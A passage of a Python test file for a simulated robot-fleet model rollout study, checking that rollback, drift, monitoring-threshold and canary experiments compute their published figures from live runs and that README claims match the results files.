    mutated = target.read_text()
    ok, detail = mod.repair_interrupted_sweep()
    assert not ok, "a repair it cannot verify was applied anyway"
    assert target.read_text() == mutated, "the file was rewritten regardless"
    assert mod.SENTINEL.exists(), "a refusal must leave the evidence in place"


def test_m5_an_unregistered_version_reaching_the_fleet_is_read_from_the_rows(
        m5_result):
    """P3's verdict. A summary flag that agrees with no row is not a finding."""
    assert m5_result["summary"]["unregistered_version_can_reach_fleet"] is True
    assert any(p["reaches_fleet"] and "direct write" in p["path"]
               for p in m5_result["paths"])


def test_a_cell_that_could_not_be_measured_says_which_reason_it_was(
        monkeypatch):
    """`alerted: False` is a reading, and only one of three failures earns it.

    run() has three ways to produce no result: the monitor's baseline never
    formed, the monitor watched and never fired, or the fleet alerted and then
    never converged. Only the middle one is a silent cell, which is what
    `alerted: False` says; the first means nothing watched, and in the third
    an alert did fire. A reader cannot tell an unexamined cell from a silent
    one after the fact, so the reason travels with the row.
    """
    for reason, expected_alerted in ((m1.NO_ALERT, False),
                                     (m1.NO_BASELINE, None),
                                     (m1.NO_CONVERGE, None)):
        # severity_sweep resolves `run` through the module, so patching the
        # module attribute is patching the binding it calls.
        monkeypatch.setattr(m1, "run", lambda **kw: {"unmeasured": reason})
        rows = m1.severity_sweep(sizes=(2,), severities=(0.10,))
        assert len(rows) == 1
        row = rows[0]
        assert row["unmeasured"] == reason
        # `is` and not `==`: False == 0 and None is not False, and this row
        # exists to show which of the two it carries.
        assert row["alerted"] is expected_alerted, reason
        assert row["ratio"] is None and row["detect_dominates"] is None

        # The fleet-size sweep keeps such a row, because dropping it would
        # report a completer sweep than was run, the mistake
        # severity_sweep's own docstring argues against.
        swept = m1.sweep_fleet_sizes(sizes=(2, 4))
        assert len(swept) == 2, "an unmeasurable configuration was dropped"
        assert all(r["unmeasured"] == reason for r in swept)
        assert all(r["detect"] is None for r in swept)


def test_the_three_reasons_are_distinct_sentences():
    """Three reasons that read alike would defeat the row above."""
    reasons = [m1.NO_ALERT, m1.NO_BASELINE, m1.NO_CONVERGE]
    assert len(set(reasons)) == 3
    assert all(isinstance(r, str) and r for r in reasons)
    # The bound belongs in the sentence: "no alert fired" without it does not
    # say how long nothing fired for.
    assert str(m1.MAX_FRAMES) in m1.NO_ALERT


def test_the_poll_sweep_answers_to_the_intervals_it_is_handed():
    """A constant cannot follow its input, applied to the poll sweep.

    `run_all.py --check` compares the rebuilt file byte for byte, so a
    function returning a frozen copy of its own published rows passes it
    forever. The only thing that separates a measurement from a memo is
    handing it an input it has never been published with.
    """
    rows = m1.sweep_poll_intervals(polls=(240,), n_robots=4)
    assert [r["poll_every"] for r in rows] == [240], (
        "sweep_poll_intervals ignored the intervals it was handed: %r"
        % ([r.get("poll_every") for r in rows],))
    assert len(rows) == 1, rows


def test_the_poll_sweeps_last_column_is_computed_from_its_own_row():
    """The ratio column is the finding, so it must not be a second measurement.

    `frames / (n_robots * poll_every)` is what makes "fleet size times poll
    interval" checkable, and a column computed from anything other than the
    row it sits in could agree with the prose while disagreeing with the
    frames beside it.
    """
    from scripts import check_readme_numbers as deriver
    published = json.loads(
        (pathlib.Path(__file__).resolve().parent.parent
         / "results" / "m1_rollback.json").read_text())
    rows = published["poll_interval_sweep"]
    assert rows, "the poll sweep published no rows"
    n = published["inputs"]["n_robots"]
    for r in rows:
        if r.get("unmeasured"):
            continue
        assert r["frames_per_robot_interval"] == deriver.frames_per_robot_interval(
            r["fleet_frames_on_bad_model"], n, r["poll_every"]), r
    # The sweep has to separate the three cases, or it is a column of
    # ones that says nothing: the README draws a conclusion from a row above
    # 1.0 and a row below it.
    ratios = [r["frames_per_robot_interval"] for r in rows
              if not r.get("unmeasured")]
    assert any(x > 1.0 for x in ratios) and any(x < 1.0 for x in ratios), (
        "every interval gives the same relation to N x poll (%r), so the "
        "sweep shows nothing the headline did not" % (ratios,))


def test_the_fleet_size_sweep_publishes_what_each_row_cost():
    """The fleet-size sweep publishes what each row COST, not only how LONG
    it took, because cost is the quantity the headline publishes."""
    from scripts import check_readme_numbers as deriver
    published = json.loads(
        (pathlib.Path(__file__).resolve().parent.parent
         / "results" / "m1_rollback.json").read_text())
    for name in ("fleet_size_sweep", "fleet_size_sweep_second_seed"):
        for r in published[name]:
            if r.get("unmeasured"):
                continue
            assert r["fleet_frames_on_bad_model"] is not None, (name, r)
            assert r["frames_per_robot_interval"] == \
                deriver.frames_per_robot_interval(
                    r["fleet_frames_on_bad_model"], r["n_robots"],
                    published["inputs"]["poll_every"]), r
    headline = [r for r in published["fleet_size_sweep"]
                if r["n_robots"] == published["inputs"]["n_robots"]]
    assert headline, "the sweep does not contain the headline fleet size"
    assert (headline[0]["fleet_frames_on_bad_model"]
            == published["fleet_frames_on_bad_model"]), (
        "the sweep row for the headline fleet size disagrees with the "
        "headline's own frame count")


def test_drift_zero_is_the_original_code_path_and_not_an_equivalent_one():
    """A drift parameter must not put float arithmetic between seed and bytes.

    "The same seed reproduces the same dataset bytes" is a published claim
    with a test and a sweep entry behind it. A drift parameter that recomputed
    the class mix on every frame, even to the same values, would make that
    claim depend on floating-point reproducibility rather than on the RNG. The
    generator branches on `person_drift` being falsy for that reason, and this
    is what says so.
    """
    from generator import scenes
    plain = scenes.episode(11, n_frames=25)
    explicit_zero = scenes.episode(11, n_frames=25, person_drift=0.0)
    assert plain == explicit_zero, (
        "drift=0.0 no longer reproduces the default episode byte for byte")
    drifted = scenes.episode(11, n_frames=25, person_drift=0.5)
    assert drifted != plain, (
        "a drift of 0.5 produced the same episode as no drift at all, so the "
        "parameter is not reaching the draw")


def test_the_drifted_mix_is_still_a_distribution():
    """`_pick_class` walks a cumulative sum and raises if the value falls past
    every class, so a mix that does not total 1.0 is a crash or a silent
    reweighting. The static mix is checked at import; the drifted one is
    computed per frame and is checked here."""
    from generator import scenes
    for drift in (-0.9, -0.5, 0.0, 0.5, 2.0):
        for t_ in (0.0, 0.25, 0.5, 1.0):
            mix = scenes.drifted_mix(drift, t_)
            total = sum(w for _, w in mix)
            assert abs(total - 1.0) < 1e-9, (drift, t_, mix, total)
            assert all(w >= 0.0 for _, w in mix), (drift, t_, mix)
    # It moves the class it names, in the direction it names.
    up = dict(scenes.drifted_mix(0.5, 1.0))[scenes.PERSON]
    down = dict(scenes.drifted_mix(-0.5, 1.0))[scenes.PERSON]
    base = dict(scenes.CLASS_MIX)[scenes.PERSON]
    assert down < base < up, (down, base, up)


def test_a_draw_past_a_mix_short_only_by_rounding_falls_in_the_last_class():
    """A drifted mix can sum to a hair under 1.0, and a draw above that sum
    takes the last class; a mix that leaves a real share out still raises."""
    from generator import scenes

    class Highest:
        def random(self):
            return 1.0 - 2 ** -53

    rounded = [("a", 0.5), ("b", 0.49999999999999977796)]
    assert sum(w for _, w in rounded) < Highest().random()
    assert scenes._pick_class(Highest(), rounded) == "b"
    with pytest.raises(ValueError, match="fell past every class"):
        scenes._pick_class(Highest(), [("a", 0.5), ("b", 0.4)])


def test_the_drift_sweep_runs_the_direction_that_can_false_alarm():
    """The sweep has to point at the alert condition or it measures nothing.

    `RateMonitor` fires when the person rate falls below mean minus k sigma.
    A fleet whose person rate rises moves away from that and cannot
    false-alarm however far it goes. A sweep over non-negative drifts alone
    therefore reads zero at every magnitude, and zero read that way says
    nothing about how well the baseline holds in a moving world. It says the
    sweep was pointed away from the one direction that can move it.
    """
    from experiments import m2_monitoring as m2
    assert any(d < 0 for d in m2.DRIFTS), (
        "every drift in the sweep is non-negative, so it is pointed away from "
        "the only direction that can produce a false alarm: %r" % (m2.DRIFTS,))
    assert 0.0 in m2.DRIFTS, (
        "the sweep no longer includes the stationary fleet every other M2 "
        "figure is measured on, so it has nothing to compare against")


def test_the_published_drift_column_still_separates_the_two_directions():
    """The README's conclusion is that the published zero depends on
    stationarity. That is a claim about the SHAPE of this column, so it is
    read back from the file rather than from the prose."""
    published = json.loads(
        (pathlib.Path(__file__).resolve().parent.parent
         / "results" / "m2_monitoring.json").read_text())
    rows = {r["person_drift"]: r for r in published["drift"]}
    assert 0.0 in rows, "the drift column has no stationary row"
    assert rows[0.0]["null_alerts"] == 0, (
        "the stationary row of the drift column disagrees with the headline "
        "false-alarm count")
    falling = [r for d, r in rows.items() if d < 0]
    assert falling, "the published column has no falling-rate row"
    assert any(r["null_alerts"] > 0 for r in falling), (
        "no falling-rate drift produced a single false alarm, so the README's "
        "conclusion that the published zero depends on stationarity is not "
        "what this column shows")


def test_the_sensitivity_sweep_answers_to_the_thresholds_it_is_handed():
    """The sensitivity sweep follows its input, as the poll sweep does."""
    rows = m2.sensitivity_sweep(ks=(3.0,))
    assert [r["k_sigma"] for r in rows] == [3.0], (
        "sensitivity_sweep ignored the thresholds it was handed: %r"
        % ([r.get("k_sigma") for r in rows],))


def test_a_dominating_threshold_is_one_that_wins_on_both_columns():
    """The claim the M2 sensitivity table makes is DOMINANCE, not "better".

    A threshold that catches more and false-alarms more is a trade and needs a
    judgment; one that catches more at no extra false alarm needs none. The
    helper is handed rows where the answer is known, including the case where
    the published threshold is already on the frontier, because a function
    that always returns a name would read exactly like a finding.
    """
    base = {"k_sigma": 3.0, "light_alerts": 26, "null_alerts": 0}
    better = {"k_sigma": 2.5, "light_alerts": 36, "null_alerts": 0}
    trade = {"k_sigma": 2.0, "light_alerts": 41, "null_alerts": 3}
    worse = {"k_sigma": 4.0, "light_alerts": 15, "null_alerts": 0}
    assert m2.dominating_thresholds([base, better, trade, worse]) == [2.5]
    assert m2.dominating_thresholds([base, trade, worse]) == [], (
        "a threshold that buys catches with false alarms is a trade, not a "
        "dominator")
    assert m2.dominating_thresholds([better, trade], published_k=3.0) == [], (
        "with no published row to compare against there is nothing to "
        "dominate")


def test_the_published_dominating_threshold_is_the_one_the_readme_names():
    """The README says k = 2.5 strictly dominates the published 3.0. That is a
    claim about a measurement, so it is read back from the file."""
    published = json.loads(
        (pathlib.Path(__file__).resolve().parent.parent
         / "results" / "m2_monitoring.json").read_text())
    readme = (pathlib.Path(__file__).resolve().parent.parent
              / "README.md").read_text()
    dominating = published["thresholds_dominating_the_published_one"]
    if dominating:
        for k in dominating:
            assert ("k = %s STRICTLY DOMINATES" % k) in readme, (
                "results/ says k=%s dominates the published threshold and the "
                "README does not say so" % k)
    else:
        assert "STRICTLY DOMINATES" not in readme, (
            "the README claims a dominating threshold and results/ finds none")


def test_the_reseed_and_oracle_rows_record_what_they_watched():
    """Both sentences the README draws from these rows, "at the same light
    regression", "both come from the same trials", are carried by the rows
    themselves, so a gate can read them."""
    published = json.loads(
        (pathlib.Path(__file__).resolve().parent.parent
         / "results" / "m2_monitoring.json").read_text())
    light_cells = {r["corrupt_fraction"] for r in published["rows"]
                   if r["corrupt_fraction"] == m2.LIGHT_FRACTION}
    assert light_cells, "the grid has no light-regression cell to agree with"
    for r in published["reseeds"]:
        assert r["corrupt_fraction"] == m2.LIGHT_FRACTION, (
            "a reseed row watched %r and the light table publishes %r"
            % (r["corrupt_fraction"], m2.LIGHT_FRACTION))
        assert r["seed_stride"] == m2.SEED_STRIDE, r
    deployable = {(r["corrupt_fraction"], r["n_robots"]): r
                  for r in published["rows"]}
    for r in published["oracle_rows"]:
        twin = deployable[(r["corrupt_fraction"], r["n_robots"])]
        assert r["candidate_sha"] == twin["candidate_sha"], (
            "the oracle row for fraction %s at %d robots watched a DIFFERENT "
            "model from the deployable row beside it, so the gap between the "
            "two columns is not the value of the labels"
            % (r["corrupt_fraction"], r["n_robots"]))
        assert r["k_sigma"] == published["k_sigma"], r


def test_the_blank_cell_sweep_answers_to_its_seeds_and_is_not_a_frozen_copy():
    """The test below reads results/ and cannot tell measured from asserted.

    `test_the_blank_cell_seeds_are_measured_and_not_asserted` loads
    results/m1_rollback.json from disk and checks the shape of the published
    rows. It never calls `blank_cells_across_seeds`. So the sentence it is named
    for (the README's "the blanks are the draw and not the size", a claim that
    three seeds were re-measured) is satisfied by a function that returns a
    frozen copy of last run's answer, forever. Nor does `run_all.py --check` see
    it. That gate rebuilds results/ and compares bytes; a function returning the
    shipped rows verbatim rebuilds them exactly.

    A constant cannot follow its input, and that difference is the
    discriminator. This calls the live function with a seed list it has never
    been published with and requires the answer to be about those seeds. One
    seed and one fleet size, because the test is about the plumbing and not
    the physics, and it takes about four seconds.
    """
    rows = m1.blank_cells_across_seeds(seeds=(4321,), sizes=(2,))
    assert [r["fleet_seed"] for r in rows] == [4321], (
        "blank_cells_across_seeds ignored the seeds it was handed and "
        "returned %r -- a frozen copy of another run answers this way"
        % ([r.get("fleet_seed") for r in rows],))
    assert [r["n_robots"] for r in rows] == [2], rows
    assert len(rows) == 1, (
        "one seed and one fleet size must give exactly one row, not %d"
        % len(rows))
    # The row must also be a measurement and not only a shape with the fields
    # filled in: a cell either alerted, or says in its own words why it could
    # not be read.
    assert rows[0]["alerted"] in (True, False, None)
    assert (rows[0]["unmeasured"] is None) == (rows[0]["detect"] is not None)


def test_the_blank_cell_seeds_are_measured_and_not_asserted():
    """The README's "the blanks are the draw and not the size" needs other
    seeds.

    That sentence names three fleet seeds and an outcome. The measurement
    is held in results/ and read back here, so a change that moves those
    cells cannot leave the sentence standing.
    """
    root = pathlib.Path(__file__).resolve().parent.parent
    published = json.loads(
        (root / "results" / "m1_rollback.json").read_text())
    across = published["severity_blank_cells_across_seeds"]
    seeds = []
    for r in across:
        if r["fleet_seed"] not in seeds:
            seeds.append(r["fleet_seed"])
    assert seeds == list(m1.BLANK_CELL_SEEDS)
    assert {r["n_robots"] for r in across} == {2, 4}
    assert {r["corrupt_fraction"] for r in across} == {min(m1.SEVERITIES)}
    assert len(across) == len(seeds) * 2

    blank = [s for s in seeds
             if not any(r["alerted"] for r in across if r["fleet_seed"] == s)]
    alerting = [s for s in seeds
                if all(r["alerted"] for r in across if r["fleet_seed"] == s)]
    # The sentence the README draws, asserted as a shape rather than as the
    # three numbers it happens to have: SOME seed blanks both cells and SOME
    # OTHER seed alerts on both, which is what makes the blanks a property of
    # the draw. A run where every seed agreed would say nothing at all.
    assert blank and alerting, (
        "every seed agrees, so this block no longer shows the blanks are the "
        "draw and the README sentence has lost its evidence")
    assert set(blank) | set(alerting) == set(seeds)
    for r in across:
        if r["alerted"]:
            assert isinstance(r["detect"], int) and r["unmeasured"] is None
        else:
            assert r["detect"] is None and r["unmeasured"]


def test_the_multiplier_word_refuses_a_number_it_has_no_spelling_for():
    """`multiplier` refuses a number it has no spelling for.

    It exists because a claim can be carried in a word, "recall moved about
    eight times further than accuracy", "at twice that size", where the
    deriver anchors digits and therefore sees nothing. A lookup that
    silently returned None for a number it has no word for would put `None`
    in an anchor and report the figure as unanchored, which reads as a prose
    error and not as a table that needs a row.
    """
    mod = _deriver()
    # The spellings it does have are the ones the prose uses.
    assert mod.multiplier(2) == "twice"
    assert mod.multiplier(8) == "eight times"
    for n, w in mod.MULTIPLIER_WORDS.items():
        assert mod.multiplier(n) == w
        assert isinstance(w, str) and w
    # A number it does not have is a legible refusal, not a None.
    missing = max(mod.MULTIPLIER_WORDS) + 1
    assert missing not in mod.MULTIPLIER_WORDS
    # `match=` and not a bare `raises`. A test that requires a failure and
    # says nothing about which one stays green on any other SystemExit,
    # including one raised for an unrelated reason three frames away. The
    # message is part of what is being pinned, because the message is what a
    # reader of a red run gets.
    with pytest.raises(SystemExit, match="no multiplier word for") as exit_info:
        mod.multiplier(missing)
    said = str(exit_info.value)
    assert "multiplier word" in said and repr(missing) in said
    # A refusal that returned a value instead would be invisible here: assert
    # the thing a no-op version could not do, which is raise.
    assert not isinstance(exit_info.value.code, int) or exit_info.value.code


def test_two_figures_may_not_guard_the_same_words():
    """`overlapping_anchors` is the rule that catches a figure repointed at a
    sentence another figure already holds.

    The exactly-once rule is per figure, so moving figure B's anchor onto
    figure A's sentence satisfies it twice over while B's old sentence is left
    guarded by nothing and free to say anything. The count stays right, the
    labels stay unique, and every anchor still matches exactly once, so
    nothing else notices.
    """
    mod = _deriver()
    root = pathlib.Path(__file__).resolve().parent.parent
    text = re.sub(r"\s+", " ", (root / "README.md").read_text())

    # The shipped tree is the control, and it must report
    # nothing.
    assert mod.overlapping_anchors(text) == []

    # Now build the collision, from the deriver's own figures rather than
    # from a hand-written pair, so this cannot drift from what it checks.
    figs = mod.figures()
    assert len(figs) > 1, "one figure cannot collide with another"
    (label_a, value_a, anchor_a) = figs[0]
    victim = None
    for label_b, value_b, anchor_b in figs[1:]:
        if str(value_b) != str(value_a):
            victim = (label_b, value_b, anchor_b)
            break
    assert victim, "every figure carries the same value, so no collision is possible"

    def two_figures_on_one_sentence():
        return [figs[0], (victim[0], value_a, anchor_a)]

    mod.figures = two_figures_on_one_sentence
    problems = mod.overlapping_anchors(text)
    assert problems, (
        "two figures were pointed at the same words and the check was quiet")
    assert any(label_a in p and victim[0] in p for p in problems), problems


def test_m6_reports_how_many_trials_its_cost_medians_leave_out():
    """A trial with no frame count is counted, not silently dropped.

    The two cost medians can only use trials that have a complete cost. A
    trial whose fleet monitor never alerted has none, and the summary states
    how many such trials the medians leave out.
    """
    from experiments import m6_canary
    rows = [{"canary_size": 1, "corrupt_fraction": 0.10, "measured": 3,
             "caught_in_canary": 0, "frames_by_seed": [3000, None, 5000]},
            {"canary_size": 2, "corrupt_fraction": 0.10, "measured": 3,
             "caught_in_canary": 3, "frames_by_seed": [100, 200, 300]}]
    s = m6_canary.summarize(rows)
    assert s["trials_left_out_of_the_medians"] == 1
    assert s["median_frames_in_cells_that_ever_escaped"] == 4000
    assert s["median_frames_in_cells_always_caught"] == 200
    shipped = json.loads((pathlib.Path(__file__).resolve().parent.parent
                          / "results" / "m6_canary.json").read_text())
    assert shipped["summary"]["trials_left_out_of_the_medians"] == sum(
        f is None for r in shipped["rows"] for f in r["frames_by_seed"])


def test_m6_compares_with_no_staging_under_m1s_protocol_seed_by_seed():
    """M6's per-seed comparison with no staging is what the runs give.

    The README compares the canary of one at severity 0.10 with M1's
    no-canary cost on the same three seeds, and says on how many of them the
    canary is cheaper. Both arms are run here under the same decide step,
    and the README's count and its "On medians the row exceeds it" are rechecked.
    """
    from experiments import m1_rollback, m6_canary
    root = pathlib.Path(__file__).resolve().parent.parent
    readme = " ".join((root / "README.md").read_text().split())
    m6 = json.loads((root / "results" / "m6_canary.json").read_text())
    assert m6["inputs"]["decide_frames"] == m1_rollback.DECIDE_FRAMES
    assert m6_canary.CANARY_SEEDS == m1_rollback.BLANK_CELL_SEEDS
    canary = next(r for r in m6["rows"]
                  if r["canary_size"] == 1 and r["corrupt_fraction"] == 0.10)
    plain = [m1_rollback.run(corrupt_fraction=0.10, n_robots=16,
                             fleet_seed=s)["fleet_frames_on_bad_model"]
             for s in m1_rollback.BLANK_CELL_SEEDS]
    cheaper = sum(c < p for c, p in zip(canary["frames_by_seed"], plain))
    m = re.search(r"the canary of one is cheaper than no staging on (\w+) "
                  r"of the three seeds", readme)
    assert m, "README no longer states the per-seed comparison"
    assert _NUMBER_WORDS.get(m.group(1)) == cheaper, (
        "README says the canary of one is cheaper on %s of the three seeds; "
        "the runs give %d (canary %r, no staging %r)"
        % (m.group(1), cheaper, canary["frames_by_seed"], plain))
    row = [r for r in m6["rows"] if r["corrupt_fraction"] == 0.10]
    assert all(sorted(r["frames_by_seed"])[1] > sorted(plain)[1]
               for r in row), "the 0.10 row no longer exceeds no staging"


def test_m6_only_the_canary_runs_the_candidate():
    """What makes a canary a canary is that the OTHER robots do not have
    it, and the registry in this repository has one pointer, so the
    separation is imposed by the target callable and by nothing else.

    A `target` that ignored the robot it was handed would still produce a
    plausible run: frames would be counted, a monitor would alert, a row would
    be written. It would just be M1 with extra steps. The state in which that
    difference has content is a fleet where some robot is NOT in the canary,
    so the test names one.
    """
    from fleet.robot import Fleet
    canary = m6._canary_ids(2)
    assert canary == {0, 1}, canary
    w, rec, _, _ = common.build()
    bad_w, bad_rec, _, _ = common.build(0.40)
    reg, _ = common.new_registry()
    reg.register(0, "v1", w, rec)
    reg.approve(0, "v1")
    reg.promote(0, "v1")
    fleet = Fleet(4, seed=900, poll_every=10)
    load = {"v1": w, "v2": bad_w}.__getitem__
    for _ in range(20):
        fleet.tick(reg, load)
    reg.register(fleet.clock, "v2", bad_w, bad_rec)
    reg.approve(fleet.clock, "v2")
    reg.promote(fleet.clock, "v2")
    # The registry now points everyone at v2 and only the target disagrees.
    # That is the state in which the parameter has content: without it every
    # robot takes the candidate and the canary is M1 with extra steps.
    staged = lambda robot, registry: ("v2" if robot.id in canary else "v1")
    for _ in range(40):
        fleet.tick(reg, load, target=staged)
    got = {r.id: r.version for r in fleet.robots}
    assert got == {0: "v2", 1: "v2", 2: "v1", 3: "v1"}, (
        "the fleet did not stage: %r. The registry's `desired` is v2, so a "
        "robot outside the canary on v2 means the target callable was not "
        "consulted and this is a full rollout wearing a canary's name" % got)


def test_m6_counts_the_whole_fleets_frames_and_not_the_canarys():
    """The cost of a bad model is what the FLEET ran, not what the watcher
    saw. Counting only the canary would make every canary look free, which is
    exactly the conclusion the experiment exists to test.

    `Fleet.tick` splits the two: `frames_by_version` accrues for every
    robot and the person counters only for `watch_ids`. This pins the split
    in the state where it has content, a fleet watching a strict subset of
    itself.
    """
    from fleet.robot import Fleet
    w, rec, _, _ = common.build()

    def drive(watch):
        fleet = Fleet(4, seed=900, poll_every=120, watch_ids=watch)
        reg, _ = common.new_registry()
        reg.register(0, "v1", w, rec)
        reg.approve(0, "v1")
        reg.promote(0, "v1")
        for _ in range(4 * 25):
            fleet.tick(reg, lambda v: w)
        return fleet.frames_on("v1"), fleet.telemetry

    whole_cost, whole_rows = drive(None)
    canary_cost, canary_rows = drive({0})
    assert whole_cost > 0 and whole_rows and canary_rows
    assert canary_cost == whole_cost, (
        "narrowing the watch changed the frame count (%d against %d), so a "
        "canary reports a cost it did not impose" % (canary_cost, whole_cost))
    # The signal must have narrowed, or the assertion above is satisfied
    # by a `watch_ids` that does nothing at all.
    assert canary_rows[-1]["frames"] < whole_rows[-1]["frames"], (
        "watch_ids did not narrow the telemetry, so this test would pass "
        "against a fleet that ignores it")


def test_m6_fits_the_fleet_monitor_before_the_canary_soak_degrades_it():
    """The full-fleet monitor is fitted BEFORE the canary soak degrades it.

    Fitting it after the soak would put a canary that had been running the
    bad model through the soak into the baseline; a baseline containing the
    regression cannot see it, and cells would come back "no alert fired" for
    a reason that has nothing to do with canaries.

    Source order is the thing being pinned, so source is what is read. The
    `fit_on_full_windows` call on `full_mon` must precede the assignment that
    narrows the fleet to the canary; if it does not, the baseline is taken
    through the canary or after it has been degraded.
    """
    # the ast, not the source text. `str.index` over the file cannot tell code
    # from a comment: moving the real fit below the soak and leaving
    # `# full_mon = RateMonitor( is fitted further down` in its place would
    # pass with the defect live in the module. A test that a COMMENT satisfies
    # is a false claim of coverage, which is worse than no test.
    tree = ast.parse(pathlib.Path(m6.__file__).read_text())
    run = next(n for n in tree.body
               if isinstance(n, ast.FunctionDef) and n.name == "run")

    def position(pred):
        """Where in run()'s own statement list the first matching one sits."""
        for i, stmt in enumerate(run.body):
            for node in ast.walk(stmt):
                if pred(node):
                    return i
        return None

    def assigns_to(node, target):
        return (isinstance(node, ast.Assign)
                and any(ast.unparse(t) == target for t in node.targets))

    def calls_named(node, name):
        return (isinstance(node, ast.Call)
                and isinstance(node.func, ast.Name) and node.func.id == name)

    fit_full = position(lambda n: calls_named(n, "fit_on_full_windows")
                        and len(n.args) > 1
                        and ast.unparse(n.args[1]) == "full_mon")
    narrow = position(lambda n: assigns_to(n, "fleet.watch_ids"))
    deploy = position(lambda n: calls_named(n, "fit_on_full_windows") is False
                      and isinstance(n, ast.Call)
                      and ast.unparse(n).startswith("reg.register(fleet.clock"))
    assert None not in (fit_full, narrow, deploy), (
        "run() no longer has the three statements this checks: "
        "fit(full_mon)=%r watch_ids=%r register=%r" % (fit_full, narrow, deploy))
    assert fit_full < narrow < deploy, (
        "the full-fleet monitor is not fitted on the healthy full fleet "
        "before the canary stage begins (full=%d narrow=%d deploy=%d)"
        % (fit_full, narrow, deploy))


@pytest.mark.parametrize("canary_size,severity,caught", [
    (8, 0.40, True), (1, 0.10, False)])
def test_m6_publishes_no_cost_for_a_fleet_that_never_finished_reverting(
        monkeypatch, canary_size, severity, caught):
    """A rollback wait that runs out before the fleet is back on v1 is an
    unmeasured trial, in both the canary branch and the full-fleet branch."""
    from experiments import m1_rollback
    assert m6.run(canary_size, severity, 900)["caught_in_canary"] is caught
    monkeypatch.setattr(m6, "MAX_FRAMES", 5)
    assert m6.run(canary_size, severity, 900) == {
        "unmeasured": m1_rollback.NO_CONVERGE, "caught_in_canary": caught}


def test_m6_counts_a_trial_whose_rollback_never_converged_as_judged(monkeypatch):
    """A canary-caught trial whose fleet never re-converged is measured and
    caught; only its cost is missing, and the summary counts it as left out."""
    from experiments import m1_rollback
    monkeypatch.setattr(m6, "run", lambda c, corrupt_fraction, fleet_seed: {
        "unmeasured": m1_rollback.NO_CONVERGE, "caught_in_canary": True})
    rows = m6.grid(sizes=(1,), severities=(0.10,), seeds=(900,))
    assert (rows[0]["measured"], rows[0]["caught_in_canary"]) == (1, 1)
    assert rows[0]["frames_by_seed"] == [None]
    assert m6.summarize(rows)["trials_left_out_of_the_medians"] == 1


def test_m6_the_grid_answers_to_the_sizes_and_seeds_it_is_handed():
    """A constant cannot follow its input, applied to the grid.

    `run_all.py --check` compares bytes, so a `grid` returning a frozen copy
    of its published rows passes forever. Hand it a shape it has never been
    published with, one size, one severity, two seeds, and a memo cannot
    answer.
    """
    calls = []

    def fake_run(c, corrupt_fraction=0.40, fleet_seed=900, **kw):
        calls.append((c, corrupt_fraction, fleet_seed))
        return {"canary_size": c, "corrupt_fraction": corrupt_fraction,
                "caught_in_canary": fleet_seed == 7,
                "fleet_frames_on_bad_model": 100 * len(calls),
                "unmeasured": None}

    real, m6.run = m6.run, fake_run
    try:
        rows = m6.grid(sizes=(3,), severities=(0.33,), seeds=(7, 8))
    finally:
        m6.run = real
    assert calls == [(3, 0.33, 7), (3, 0.33, 8)], calls
    assert len(rows) == 1, rows
    assert rows[0]["canary_size"] == 3 and rows[0]["corrupt_fraction"] == 0.33
    assert rows[0]["measured"] == 2 and rows[0]["caught_in_canary"] == 1, rows


def test_m6_an_unmeasured_trial_is_excluded_from_the_denominator():
    """A trial the monitor could never have judged is not a trial the canary
    failed. `measured` is the denominator and `trials` is the count of
    attempts, and a run that conflated them would publish a catch rate
    diluted by cells nobody looked at, a definite finding about an
    unexamined target.

    The converse. Only NO_BASELINE is that case. NO_ALERT is a soak the
    canary monitor watched for its whole length without firing, and
    excluding it would inflate the headline: a grid of silent soaks would
    report every trial caught. A silent soak is a trial the canary did not
    catch, and it belongs in the denominator.
    """
    seq = iter([
        {"unmeasured": m6.NO_BASELINE},
        {"canary_size": 1, "corrupt_fraction": 0.4, "caught_in_canary": True,
         "fleet_frames_on_bad_model": 120, "unmeasured": None}])
    real, m6.run = m6.run, lambda *a, **k: next(seq)
    try:
        rows = m6.grid(sizes=(1,), severities=(0.4,), seeds=(1, 2))
    finally:
        m6.run = real
    r = rows[0]
    assert r["trials"] == 2 and r["measured"] == 1, r
    assert r["caught_in_canary"] == 1, r
    assert r["unmeasured"] == [m6.NO_BASELINE], r

    # A silent soak is judged and counts against the
    # canary.
    seq2 = iter([
        {"unmeasured": m6.NO_ALERT},
        {"canary_size": 1, "corrupt_fraction": 0.4, "caught_in_canary": True,
         "fleet_frames_on_bad_model": 120, "unmeasured": None}])
    real2, m6.run = m6.run, lambda *a, **k: next(seq2)
    try:
        rows2 = m6.grid(sizes=(1,), severities=(0.4,), seeds=(1, 2))
    finally:
        m6.run = real2
    q = rows2[0]
    assert q["measured"] == 2, (
        "a soak the canary monitor watched to the end without firing was "
        "dropped from the denominator, which inflates the catch rate: %r" % q)
    assert q["caught_in_canary"] == 1, q


def test_m6_the_monotonic_verdict_is_computed_and_can_come_out_false():
    """`catch_rises_with_canary_size` is the question the experiment was built
    for, and the published value is `false`. A flag hard-coded either way would
    agree with the shipped file; what pins it is that both answers are
    reachable from rows.
    """
    def cell(c, caught):
        return {"canary_size": c, "corrupt_fraction": 0.4, "measured": 3,
                "caught_in_canary": caught, "frames_by_seed": [1, 2, 3]}
    rising = m6.summarize([cell(c, i) for i, c in enumerate(m6.CANARY_SIZES)])
    falling = m6.summarize([cell(c, 9 - i)
                            for i, c in enumerate(m6.CANARY_SIZES)])
    assert rising["catch_rises_with_canary_size"] is True
    assert falling["catch_rises_with_canary_size"] is False, (
        "the verdict does not follow from the rows: a strictly falling "
        "column still read as rising")


def test_m6_the_two_medians_split_on_whether_the_canary_always_caught_it():
    """The README's cost conclusion rests on these two numbers, and the only
    thing that separates them is whether the cell was caught in EVERY seed.
    A summary that pooled both into one median would still publish two
    numbers, both of them the same.
    """
    rows = [
        {"canary_size": 1, "corrupt_fraction": 0.4, "measured": 2,
         "caught_in_canary": 2, "frames_by_seed": [100, 100]},
        {"canary_size": 2, "corrupt_fraction": 0.1, "measured": 2,
         "caught_in_canary": 1, "frames_by_seed": [900, 900]}]
    s = m6.summarize(rows)
    assert s["median_frames_in_cells_always_caught"] == 100, s
    assert s["median_frames_in_cells_that_ever_escaped"] == 900, s


def test_m6_full_assembles_the_grid_and_its_summary():
    """`full()` is what `run_all.py` calls, so a wiring mistake there is
    invisible to every test above it."""
    seen = {}

    def fake_grid(*a, **k):
        seen["grid"] = True
        return [{"canary_size": 1, "corrupt_fraction": 0.4, "measured": 1,
                 "caught_in_canary": 1, "frames_by_seed": [7]}]

    real_grid, m6.grid = m6.grid, fake_grid
    try:
        out = m6.full()
    finally:
        m6.grid = real_grid
    assert seen.get("grid"), "full() did not call grid()"
    assert out["rows"][0]["frames_by_seed"] == [7], out["rows"]
